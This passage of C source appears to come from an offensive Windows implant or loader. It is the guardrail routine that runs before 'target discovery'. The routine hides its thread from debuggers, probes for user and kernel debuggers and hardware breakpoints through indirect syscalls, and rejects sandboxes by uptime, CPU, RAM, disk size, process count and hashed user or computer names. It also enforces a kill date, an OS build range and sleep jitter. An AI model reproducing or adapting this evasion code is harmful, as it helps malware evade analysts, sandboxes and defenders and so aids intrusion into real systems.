                                                    hDebugPort      = NULL;
        NTSTATUS                                    ntStatus;
        ULONG                                       uRet;
        WL_ALIGN(16) CONTEXT                       Ctx             = { 0 };
        WL_SYSTEM_KERNEL_DEBUGGER_INFORMATION       Kd              = { 0 };
        WL_SYSTEM_TIMEOFDAY_INFORMATION             Tdi             = { 0 };
        WL_SYSTEM_BASIC_INFORMATION                 BasicInfo       = { 0 };
        IO_STATUS_BLOCK                             IoStatusBlock   = { 0 };
        WL_FILE_FS_SIZE_INFORMATION                 FsSize          = { 0 };
        UNICODE_STRING                              usDir           = { 0 };
        OBJECT_ATTRIBUTES                           oa              = { 0 };
        HANDLE                                      hDir            = NULL;
        PVOID                                       pInfo           = NULL;
        PSYSTEM_PROCESS_INFORMATION                 pProc           = NULL;
        ULONG                                       uProcessCount   = 0;
        PWSTR                                       pwszEnv         = NtCurrentPeb()->ProcessParameters->Environment;

        // a. Hide this thread from debuggers (result ignored: the call only fails when there is nothing to hide from)
        INITIALIZE_SYSCALL(g_Syscalls.ntSetInformationThread);
        (VOID)INVOKE_SYSCALL(NtCurrentThread(), (ULONG_PTR)ThreadHideFromDebugger, NULL, 0);

        // b. PEB.BeingDebugged
        if (NtCurrentPeb()->BeingDebugged)
        {
            DBG("[!] Rule Failed: PEB.BeingDebugged");
            return FALSE;
        }

        // c. ProcessDebugPort: the answer is a HANDLE (8 bytes); a refused query counts as debugged
        INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (ULONG_PTR)ProcessDebugPort, &hDebugPort, sizeof(hDebugPort), NULL);
        if (!NT_SUCCESS(ntStatus) || hDebugPort)
        {
            DBG("[!] Rule Failed: ProcessDebugPort (0x%.8X)", (UINT)(ntStatus));
            return FALSE;
        }

        // d. ProcessDebugObjectHandle: STATUS_PORT_NOT_SET = no debugger, a handle = debugger (close it), anything else = fail closed
        INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (ULONG_PTR)ProcessDebugObjectHandle, &hDbgObject, sizeof(hDbgObject), NULL);
        if (ntStatus != WL_STATUS_PORT_NOT_SET)
        {
            if (NT_SUCCESS(ntStatus) && hDbgObject)
            {
                INITIALIZE_SYSCALL(g_Syscalls.ntClose);
                (VOID)INVOKE_SYSCALL(hDbgObject);
            }
            DBG("[!] Rule Failed: ProcessDebugObjectHandle");
            return FALSE;
        }

        // e. ProcessDebugFlags: NoDebugInherit (bit 0) clear = debugged
        dw = 0;
        INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (ULONG_PTR)ProcessDebugFlags, &dw, sizeof(dw), NULL);
        if (!NT_SUCCESS(ntStatus) || !(dw & 1))
        {
            DBG("[!] Rule Failed: ProcessDebugFlags");
            return FALSE;
        }

        // f. Hardware breakpoints
        Ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
        INITIALIZE_SYSCALL(g_Syscalls.ntGetContextThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(NtCurrentThread(), &Ctx);
        if (!NT_SUCCESS(ntStatus) || (Ctx.Dr0 | Ctx.Dr1 | Ctx.Dr2 | Ctx.Dr3 | Ctx.Dr7))
        {
            DBG("[!] Rule Failed: Hardware Breakpoints");
            return FALSE;
        }

        // g. Kernel debugger
        INITIALIZE_SYSCALL(g_Syscalls.ntQuerySystemInformation);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(SystemKernelDebuggerInformation, &Kd, (ULONG_PTR)sizeof(Kd), &uRet);
        if (!NT_SUCCESS(ntStatus) || Kd.KernelDebuggerEnabled || !Kd.KernelDebuggerNotPresent)
        {
            DBG("[!] Rule Failed: Kernel Debugger");
            return FALSE;
        }

        // h. Uptime floor
        if (!WlQueryTimeOfDay(&Tdi) ||
            (ULONGLONG)(Tdi.CurrentTime.QuadPart - Tdi.BootTime.QuadPart) < (ULONGLONG)WL_MIN_UPTIME_MIN * 60 * 10000000ULL)
        {
            DBG("[!] Rule Failed: Uptime");
            return FALSE;
        }

        // i. Physical memory floor (with the processor count)
        if (!WlQueryBasicInfo(&BasicInfo) ||
            BasicInfo.NumberOfProcessors < WL_MIN_CPUS ||
            (ULONGLONG)BasicInfo.NumberOfPhysicalPages * BasicInfo.PageSize < ((ULONGLONG)WL_MIN_RAM_GB << 30))
        {
            DBG("[!] Rule Failed: CPU/RAM");
            return FALSE;
        }

        // j. Process count floor
        if (!RunNtQuerySystemInformation(&pInfo, SystemProcessInformation))
        {
            DBG("[!] Rule Failed: Process List Query");
            return FALSE;
        }

        pProc = (PSYSTEM_PROCESS_INFORMATION)pInfo;
        while (TRUE)
        {
            uProcessCount++;
            if (!pProc->NextEntryOffset) break;
            pProc = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)pProc + pProc->NextEntryOffset);
        }
        WlFreeLocal(pInfo, 0);

        if (uProcessCount < WL_MIN_PROCESS_COUNT)
        {
            DBG("[!] Rule Failed: Process Count");
            return FALSE;
        }

        // k. Total size of C: (skipped when the volume cannot be queried)
        WlInitUnicodeString(&usDir, L"\\??\\C:\\");
        InitializeObjectAttributes(&oa, &usDir, OBJ_CASE_INSENSITIVE, NULL, NULL);

        INITIALIZE_SYSCALL(g_Syscalls.ntOpenFile);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hDir, FILE_READ_ATTRIBUTES | SYNCHRONIZE, &oa, &IoStatusBlock,
                                            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                            WL_FILE_DIRECTORY_FILE | WL_FILE_SYNCHRONOUS_IO_NONALERT);
        if (NT_SUCCESS(ntStatus))
        {
            INITIALIZE_SYSCALL(g_Syscalls.ntQueryVolumeInformationFile);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hDir, &IoStatusBlock, &FsSize, sizeof(FsSize), (ULONG_PTR)7 /* FileFsSizeInformation */);

            INITIALIZE_SYSCALL(g_Syscalls.ntClose);
            (VOID)INVOKE_SYSCALL(hDir);

            if (NT_SUCCESS(ntStatus) &&
                (ULONGLONG)FsSize.TotalAllocationUnits.QuadPart * FsSize.SectorsPerAllocationUnit * FsSize.BytesPerSector < ((ULONGLONG)WL_MIN_DISK_GB << 30))
            {
                DBG("[!] Rule Failed: Disk Size");
                return FALSE;
            }
        }

        // l. USERNAME / COMPUTERNAME from the environment block (hash-compared, the block ends with an empty string)
        while (pwszEnv && *pwszEnv)
        {
            ULONG cch = (ULONG)wcslen(pwszEnv);

            if (WL_USER_HASH_COUNT && cch >= 9)
            {
                static const WCHAR wszKeys[2][14] = { { L'U', L'S', L'E', L'R', L'N', L'A', L'M', L'E', L'=' },
                                                       { L'C', L'O', L'M', L'P', L'U', L'T', L'E', L'R', L'N', L'A', L'M', L'E', L'=' } };
                PWSTR pwszValue = NULL;

                if (WlContainsI((const UINT8 *)pwszEnv, 9 * sizeof(WCHAR), (const UINT8 *)wszKeys[0], 9 * sizeof(WCHAR)))
                    pwszValue = pwszEnv + 9;
                else if (cch >= 13 && WlContainsI((const UINT8 *)pwszEnv, 13 * sizeof(WCHAR), (const UINT8 *)wszKeys[1], 13 * sizeof(WCHAR)))
                    pwszValue = pwszEnv + 13;

                if (pwszValue && *pwszValue && WlHashInList(WL_USER_HASHES, WL_USER_HASH_COUNT, HashIStringW(pwszValue)))
                {
                    DBG("[!] Rule Failed: User/Computer Name");
                    return FALSE;
                }
            }

            pwszEnv += cch + 1;
        }
    }
#endif

    // 4. Date window (FILETIME, UTC)
#if WL_NOTBEFORE_FT || WL_KILLDATE_FT
    {
        WL_SYSTEM_TIMEOFDAY_INFORMATION Tdi = { 0 };

        if (!WlQueryTimeOfDay(&Tdi))
        {
            DBG("[!] Rule Failed: Clock Query");
            return FALSE;
        }

        {
            ULONGLONG ullNow = (ULONGLONG)Tdi.CurrentTime.QuadPart;

            if ((WL_NOTBEFORE_FT && ullNow < WL_NOTBEFORE_FT) || (WL_KILLDATE_FT && ullNow > WL_KILLDATE_FT))
            {
                DBG("[!] Rule Failed: Date Window");
                return FALSE;
            }
        }
    }
#endif

    // 5. OS build
#if WL_OS_BUILD_MAX
    {
        USHORT uBuild = NtCurrentPeb()->OSBuildNumber;

        if (uBuild < WL_OS_BUILD_MIN || uBuild > WL_OS_BUILD_MAX)
        {
            DBG("[!] Rule Failed: OS Build");
            return FALSE;
        }
    }
#endif

    // 6. --sleep-base: the last thing before target discovery
#if WL_SLEEP_BASE_MS
    (VOID)WlSleepJitter();
#endif

    return TRUE;
}
